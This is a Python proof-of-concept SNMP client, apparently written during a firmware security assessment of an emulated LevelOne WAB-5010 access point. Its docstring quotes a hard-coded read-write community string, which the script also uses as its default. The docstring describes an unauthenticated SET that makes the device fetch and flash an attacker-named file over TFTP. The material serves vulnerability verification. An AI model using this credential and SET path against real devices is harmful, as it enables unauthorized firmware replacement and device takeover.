#!/usr/bin/env python3
"""poc_snmp_upgrade.py -- standard-library SNMPv1/v2c client (no snmp tools needed) used for B14-22.

It was written to verify, against the emulated LevelOne WAB-5010, that
  * the SNMP agent accepts the community string that is hard-coded in the firmware (sbin/snmpd 0xd7290:
    `echo "rwcommunity a1sev5y7c39k" >> /var/run/snmpd.conf`, written by /bin/systemconf at boot) and
  * a single unauthenticated SET on the vendor "Upgrade sw" object makes the agent download an
    attacker-named file with TFTP from the AC address and hand it to the firmware flash routine
    (snmpd 0x42b1e0: do_system("tftp -g -l /var/downsw.bin -r <value> <AC_IP>") ...).

usage:
  poc_snmp_upgrade.py [-H host] [-p port] [-v 1|2c] [-c community] get <oid> [<oid> ...]
  poc_snmp_upgrade.py [...] walk <oid>                 GETNEXT until the OID leaves the subtree
  poc_snmp_upgrade.py [...] set <oid>=s:<string> | <oid>=i:<int> | <oid>=x:<hex> | <oid>=a:<ipv4>
Value syntax follows the snmpset conventions. Only the target given with -H is contacted.
"""
import argparse
import socket
import sys
import time

PDU_TAG = {"get": 0xA0, "getnext": 0xA1, "set": 0xA3, "getbulk": 0xA5}
ERR = {0: "noError", 1: "tooBig", 2: "noSuchName", 3: "badValue", 4: "readOnly", 5: "genErr/wrongValue",
       6: "wrongEncoding", 10: "wrongType", 11: "wrongLength", 12: "wrongValue", 13: "noCreation",
       14: "inconsistentValue", 15: "resourceUnavailable", 16: "commitFailed", 17: "undoFailed",
       18: "authorizationError", 19: "notWritable", 20: "inconsistentName"}


def tlv(tag, content):
    n = len(content)
    if n < 0x80:
        length = bytes([n])
    else:
        raw = n.to_bytes((n.bit_length() + 7) // 8, "big")
        length = bytes([0x80 | len(raw)]) + raw
    return bytes([tag]) + length + content


def enc_int(value):
    raw = value.to_bytes((value.bit_length() + 8) // 8 or 1, "big", signed=True)
    return tlv(0x02, raw)


def enc_oid(text):
    c = [int(x) for x in text.strip(". ").split(".")]
    out = bytearray([c[0] * 40 + c[1]])
    for v in c[2:]:
        stack = [v & 0x7F]
        v >>= 7
        while v:
            stack.append((v & 0x7F) | 0x80)
            v >>= 7
        out += bytes(reversed(stack))
    return tlv(0x06, bytes(out))


def dec_oid(raw):
    c = [raw[0] // 40, raw[0] % 40]
    v = 0
    for b in raw[1:]:
        v = (v << 7) | (b & 0x7F)
        if not b & 0x80:
            c.append(v)
            v = 0
    return ".".join(map(str, c))


def parse(buf, pos=0):
    tag = buf[pos]
    pos += 1
    n = buf[pos]
    pos += 1
    if n & 0x80:
        k = n & 0x7F
        n = int.from_bytes(buf[pos:pos + k], "big")
        pos += k
    return tag, buf[pos:pos + n], pos + n


def fmt(tag, v):
    if tag == 0x02:
        return "INTEGER: %d" % int.from_bytes(v, "big", signed=True)
    if tag == 0x04:
        if v and all(32 <= b < 127 or b in (9, 10, 13) for b in v):
            return 'STRING: "%s"' % v.decode("ascii")
        return "Hex-STRING: %s" % v.hex()
    if tag == 0x05:
        return ""
    if tag == 0x06:
        return "OID: " + dec_oid(v)
    if tag in (0x40, 0x41, 0x42, 0x43, 0x46):
        name = {0x40: "IpAddress", 0x41: "Counter32", 0x42: "Gauge32", 0x43: "Timeticks", 0x46: "Counter64"}[tag]
        if tag == 0x40:
            return "IpAddress: " + ".".join(map(str, v))
        return "%s: %d" % (name, int.from_bytes(v, "big"))
    return {0x80: "No Such Object", 0x81: "No Such Instance", 0x82: "End of MIB View"}.get(tag, "tag %#x %s" % (tag, v.hex()))


def enc_value(spec):
    kind, _, data = spec.partition(":")
    if kind == "s":
        return tlv(0x04, data.encode())
    if kind == "x":
        return tlv(0x04, bytes.fromhex(data))
    if kind == "i":
        return enc_int(int(data))
    if kind == "a":
        return tlv(0x40, bytes(int(x) for x in data.split(".")))
    if kind == "u":
        return tlv(0x41, int(data).to_bytes(4, "big"))
    return tlv(0x04, spec.encode())  # default: Octet String


def in_subtree(oid, root):
    return oid == root or oid.startswith(root + ".")


def request(sock, op, version, community, varbinds, reqid):
    if op == "getbulk":
        pdu_body = enc_int(reqid) + enc_int(0) + enc_int(20) + tlv(0x30, b"".join(varbinds))
    else:
        pdu_body = enc_int(reqid) + enc_int(0) + enc_int(0) + tlv(0x30, b"".join(varbinds))
    msg = tlv(0x30, enc_int(version) + tlv(0x04, community.encode()) + tlv(PDU_TAG[op], pdu_body))
    sock.send(msg)
    data = sock.recv(65535)
    tag, body, _ = parse(data)
    if tag != 0x30:
        raise ValueError("not an SNMP message")
    tag, v, pos = parse(body)
    version_r = int.from_bytes(v, "big", signed=True)
    tag, community_r, pos = parse(body, pos)
    tag, pdu, pos = parse(body, pos)
    if tag != 0xA2:
        raise ValueError("unexpected PDU tag %#x" % tag)
    _, rid, pos = parse(pdu)
    _, est, pos = parse(pdu, pos)
    _, eix, pos = parse(pdu, pos)
    _, vbl, _ = parse(pdu, pos)
    error = int.from_bytes(est, "big", signed=True)
    out = []
    p = 0
    while p < len(vbl):
        _, vb, p = parse(vbl, p)
        _, oidv, q = parse(vb)
        vtag, val, _ = parse(vb, q)
        out.append((dec_oid(oidv), fmt(vtag, val)))
    return version_r, community_r.decode("latin-1"), error, int.from_bytes(eix, "big", signed=True), out


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("-H", "--host", default="127.0.0.1")
    ap.add_argument("-p", "--port", type=int, default=1161)
    ap.add_argument("-v", "--version", default="2c")
    ap.add_argument("-c", "--community", default="a1sev5y7c39k")
    ap.add_argument("-t", "--timeout", type=float, default=3.0)
    ap.add_argument("-P", "--src-port", type=int, default=0, help="bind the client to this local UDP port")
    ap.add_argument("-B", "--src-addr", default=None, help="bind the client to this local address")
    ap.add_argument("-r", "--retries", type=int, default=1)
    ap.add_argument("op", choices=["get", "getnext", "walk", "set", "getbulk"])
    ap.add_argument("args", nargs="+")
    a = ap.parse_args()
    version = 0 if a.version == "1" else 1
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(a.timeout)
    if a.src_port or a.src_addr:
        s.bind((a.src_addr or "0.0.0.0", a.src_port))
    s.connect((a.host, a.port))
    rc = 0
    try:
        if a.op == "walk":
            root = a.args[0].strip(". ")
            oid = root
            while in_subtree(oid, root):
                vbs = [tlv(0x30, enc_oid(oid) + b"\x05\x00")]       # VarBind ::= SEQUENCE { name, value }
                _, _, err, _, out = request(s, "getnext", version, a.community, vbs, 1)
                oid, val = out[0]
                if not in_subtree(oid, root) or val in ("No Such Object", "No Such Instance", "End of MIB View"):
                    break
                print("%s = %s" % (oid, val))
            return 0
        vbs = []
        for arg in a.args:
            if a.op == "set":
                oid, _, spec = arg.partition("=")
                vbs.append(tlv(0x30, enc_oid(oid) + enc_value(spec)))
            else:
                vbs.append(tlv(0x30, enc_oid(arg) + b"\x05\x00"))
        for attempt in range(a.retries + 1):
            try:
                v_r, c_r, err, eix, out = request(s, a.op, version, a.community, vbs, 1000 + attempt)
                break
            except ConnectionRefusedError:
                print("REFUSED: ICMP port unreachable from %s:%d (no listener on the target port)" % (a.host, a.port))
                return 3
            except socket.timeout:
                if attempt == a.retries:
                    print("TIMEOUT: no response from %s:%d (%s, community '%s', %s) after %d tries"
                          % (a.host, a.port, "v1" if version == 0 else "v2c", a.community, a.op, attempt + 1))
                    return 2
        print("response from %s:%d SNMPv%s community '%s' error-status=%d (%s) error-index=%d"
              % (a.host, a.port, v_r + 1, c_r, err, ERR.get(err, "?"), eix))
        for oid, val in out:
            print("%s = %s" % (oid, val))
        rc = 1 if err else 0
    finally:
        s.close()
    return rc


if __name__ == "__main__":
    sys.exit(main())
